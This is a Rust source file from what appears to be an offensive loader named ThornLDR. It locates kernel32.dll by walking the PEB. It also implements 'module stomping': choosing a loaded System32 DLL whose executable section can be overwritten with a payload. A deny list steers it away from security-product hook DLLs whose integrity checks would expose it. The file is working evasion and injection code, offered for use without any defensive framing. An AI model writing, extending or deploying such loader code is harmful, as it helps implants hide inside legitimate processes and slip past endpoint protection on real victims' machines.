// peb_walk.rs — Find kernel32.dll base via PEB InLoadOrderModuleList.
//
// x64 offsets (stable since Windows Vista):
//   GS:[0x60]          → *PEB
//   PEB  + 0x18        → *PEB_LDR_DATA
//   LDR  + 0x10        → InLoadOrderModuleList LIST_ENTRY (head sentinel)
//   LDR_DATA_TABLE_ENTRY layout (InLoadOrderLinks at offset 0):
//     +0x00  InLoadOrderLinks.Flink  *mut LDTE
//     +0x30  DllBase                 *mut u8
//     +0x40  SizeOfImage             u32
//     +0x48  FullDllName.Length      u16   (byte count)
//     +0x50  FullDllName.Buffer      *const u16  (full path, e.g. C:\Windows\System32\foo.dll)
//     +0x58  BaseDllName.Length      u16   (byte count, not char count)
//     +0x60  BaseDllName.Buffer      *const u16

use core::arch::asm;

#[cfg(feature = "module_stomp")]
use crate::loader::{pe_num_sections, pe_first_section};

#[cfg(feature = "module_stomp")]
const SCN_MEM_EXECUTE: u32 = 0x2000_0000;
#[cfg(feature = "module_stomp")]
const SCN_MEM_READ:    u32 = 0x4000_0000;

#[inline(always)]
unsafe fn get_peb() -> *mut u8 {
    let peb: *mut u8;
    asm!("mov {}, gs:[0x60]", out(reg) peb, options(nostack, nomem));
    peb
}

/// Size of the first RX section in `module_base`, or 0 if none.
#[cfg(feature = "module_stomp")]
unsafe fn find_rx_section_size(module_base: *const u8) -> u32 {
    for i in 0..pe_num_sections(module_base) {
        let sec   = pe_first_section(module_base).add(i as usize * 40);
        let chars = (sec.add(36) as *const u32).read_unaligned();
        if (chars & SCN_MEM_EXECUTE) != 0 && (chars & SCN_MEM_READ) != 0 {
            return (sec.add(8) as *const u32).read_unaligned(); // VirtualSize
        }
    }
    0
}

/// VirtualAddress of the first RX section in `module_base`, or 0 if none.
#[cfg(feature = "module_stomp")]
unsafe fn find_rx_section_rva(module_base: *const u8) -> u32 {
    for i in 0..pe_num_sections(module_base) {
        let sec   = pe_first_section(module_base).add(i as usize * 40);
        let chars = (sec.add(36) as *const u32).read_unaligned();
        if (chars & SCN_MEM_EXECUTE) != 0 && (chars & SCN_MEM_READ) != 0 {
            return (sec.add(12) as *const u32).read_unaligned(); // VirtualAddress
        }
    }
    0
}

#[cfg(feature = "module_stomp")]
/// Return true only if the DLL lives directly in System32 or SysWOW64.
/// Security products install hook DLLs into subdirectories of System32
/// (e.g. System32\SophosED\SophosED.dll) — those have self-integrity checks.
#[inline(always)]
unsafe fn is_in_system32(
    full_buf:        *const u16,
    full_name_chars: usize,
    base_chars:      usize,
) -> bool {
    if full_buf.is_null() || full_name_chars < base_chars + 9 { return false; }
    let slash_idx = full_name_chars - base_chars - 1;
    if slash_idx < 8 { return false; }

    const SYS32:  [u16; 8] = [b's' as u16, b'y' as u16, b's' as u16, b't' as u16,
                               b'e' as u16, b'm' as u16, b'3' as u16, b'2' as u16];
    const SYSWOW: [u16; 8] = [b's' as u16, b'y' as u16, b's' as u16, b'w' as u16,
                               b'o' as u16, b'w' as u16, b'6' as u16, b'4' as u16];

    let start = slash_idx - 8;
    let mut ok32 = true;
    let mut okwow = true;
    let mut i = 0;
    while i < 8 {
        let c  = *full_buf.add(start + i);
        let cl = if c >= b'A' as u16 && c <= b'Z' as u16 { c + 0x20 } else { c };
        if cl != SYS32[i]  { ok32  = false; }
        if cl != SYSWOW[i] { okwow = false; }
        if !ok32 && !okwow { return false; }
        i += 1;
    }
    true
}

/// Case-insensitive UTF-16 vs ASCII comparison.
#[cfg(feature = "module_stomp")]
#[inline(always)]
unsafe fn utf16_eq_ascii(buf: *const u16, ascii: &[u8]) -> bool {
    let n = ascii.len();
    let mut i = 0;
    while i < n {
        let c  = *buf.add(i);
        let cl = if c >= b'A' as u16 && c <= b'Z' as u16 { c + 0x20 } else { c };
        if cl != ascii[i] as u16 { return false; }
        i += 1;
    }
    true
}

#[cfg(feature = "module_stomp")]
/// DLLs that must never be stomped — actively called by the host process,
/// called by ThornLDR itself, or security products with self-integrity checks.
/// Overwriting any of these after they are in active use will crash the process.
unsafe fn is_denied(buf: *const u16, chars: usize) -> bool {
    match chars {
        // 9 chars
        9  => utf16_eq_ascii(buf, b"ntdll.dll")
            || utf16_eq_ascii(buf, b"gdi32.dll")
            || utf16_eq_ascii(buf, b"imm32.dll")
            || utf16_eq_ascii(buf, b"ole32.dll"),
        // 10 chars
        10 => utf16_eq_ascii(buf, b"user32.dll")
            || utf16_eq_ascii(buf, b"win32u.dll")
            || utf16_eq_ascii(buf, b"msvcrt.dll")
            || utf16_eq_ascii(buf, b"rpcrt4.dll"),
        // 11 chars
        11 => utf16_eq_ascii(buf, b"combase.dll")
            || utf16_eq_ascii(buf, b"sechost.dll")
            || utf16_eq_ascii(buf, b"shlwapi.dll")
            || utf16_eq_ascii(buf, b"hmpalert.dll"),
        // 12 chars
        12 => utf16_eq_ascii(buf, b"kernel32.dll")
            || utf16_eq_ascii(buf, b"advapi32.dll")
            || utf16_eq_ascii(buf, b"ucrtbase.dll")
            || utf16_eq_ascii(buf, b"oleaut32.dll"),
        // 13 chars
        13 => utf16_eq_ascii(buf, b"gdi32full.dll")
            || utf16_eq_ascii(buf, b"cryptbase.dll"),
        // 14 chars
        14 => utf16_eq_ascii(buf, b"kernelbase.dll"),
        _  => false,
    }
}

#[cfg(feature = "module_stomp")]
/// Walk the PEB and return the base address + RX section RVA of the first
/// loaded DLL whose RX section is large enough to hold `size_of_image` bytes,
/// that is not the current module and not on the deny list.
/// Returns (null, 0) on failure.
pub(crate) unsafe fn find_stomp_target(
    size_of_image: usize,
    self_addr:     *const u8,
) -> (*const u8, u32) {
    let peb  = get_peb();
    let ldr  = (peb.add(0x18) as *const *mut u8).read();
    let head = ldr.add(0x10) as *mut *mut u8;
    let mut entry = (*head) as *mut u8;

    while entry as *mut *mut u8 != head {
        let full_name_bytes = (entry.add(0x48) as *const u16).read_unaligned() as usize;
        let full_name_buf   = (entry.add(0x50) as *const *const u16).read_unaligned();
        let name_bytes      = (entry.add(0x58) as *const u16).read_unaligned() as usize;
        let name_buf        = (entry.add(0x60) as *const *const u16).read_unaligned();
        let dll_base        = (entry.add(0x30) as *const *const u8).read_unaligned();
        let ldte_size       = (entry.add(0x40) as *const u32).read_unaligned() as usize;

        let name_chars      = name_bytes      / 2;
        let full_name_chars = full_name_bytes / 2;

        let is_self = !dll_base.is_null()
            && self_addr >= dll_base
            && self_addr <  dll_base.add(ldte_size);

        if !is_self
            && !dll_base.is_null()
            && !name_buf.is_null()
            && find_rx_section_size(dll_base) >= size_of_image as u32
            && !is_denied(name_buf, name_chars)
            && is_in_system32(full_name_buf, full_name_chars, name_chars)
        {
            let rva = find_rx_section_rva(dll_base);
            return (dll_base, rva);
        }

        entry = (*(entry as *const *mut u8)) as *mut u8;
    }

    (core::ptr::null(), 0)
}

/// Compare a UTF-16 buffer (length = `chars` UTF-16 code units)
/// against "kernel32.dll" case-insensitively.
#[inline(always)]
unsafe fn is_kernel32(buf: *const u16, chars: usize) -> bool {
    // "kernel32.dll" = 12 UTF-16 code units
    const NAME: [u16; 12] = [
        b'k' as u16, b'e' as u16, b'r' as u16, b'n' as u16,
        b'e' as u16, b'l' as u16, b'3' as u16, b'2' as u16,
        b'.'  as u16, b'd' as u16, b'l' as u16, b'l' as u16,
    ];
    if chars != 12 { return false; }
    let mut i = 0;
    while i < 12 {
        let c = *buf.add(i);
        // Lowercase the character (A-Z → a-z)
        let cl = if c >= b'A' as u16 && c <= b'Z' as u16 { c + 0x20 } else { c };
        if cl != NAME[i] { return false; }
        i += 1;
    }
    true
}

/// Return the base address of kernel32.dll, or null on failure.
#[inline(always)]
pub unsafe fn find_kernel32() -> *const u8 {
    let peb = get_peb();
    // PEB + 0x18 = *PEB_LDR_DATA
    let ldr = (peb.add(0x18) as *const *mut u8).read();
    // LDR + 0x10 = InLoadOrderModuleList head (LIST_ENTRY sentinel)
    let head = ldr.add(0x10) as *mut *mut u8;

    // Walk the circular doubly-linked list.  Each Flink points to the
    // InLoadOrderLinks field of the next LDR_DATA_TABLE_ENTRY, which is
    // at offset 0, so the Flink value IS the LDR_DATA_TABLE_ENTRY pointer.
    let mut entry = (*head) as *mut u8;

    while entry as *mut *mut u8 != head {
        // BaseDllName.Length (u16, in bytes) at entry + 0x58
        let name_bytes = (entry.add(0x58) as *const u16).read_unaligned() as usize;
        // BaseDllName.Buffer at entry + 0x60
        let name_buf   = (entry.add(0x60) as *const *const u16).read_unaligned();
        // DllBase at entry + 0x30
        let dll_base   = (entry.add(0x30) as *const *const u8).read_unaligned();

        // Length is in bytes; each UTF-16 char is 2 bytes
        let name_chars = name_bytes / 2;

        if !name_buf.is_null() && is_kernel32(name_buf, name_chars) {
            return dll_base;
        }

        // Advance: InLoadOrderLinks.Flink is at offset 0
        entry = (*( entry as *const *mut u8 )) as *mut u8;
    }

    core::ptr::null()
}
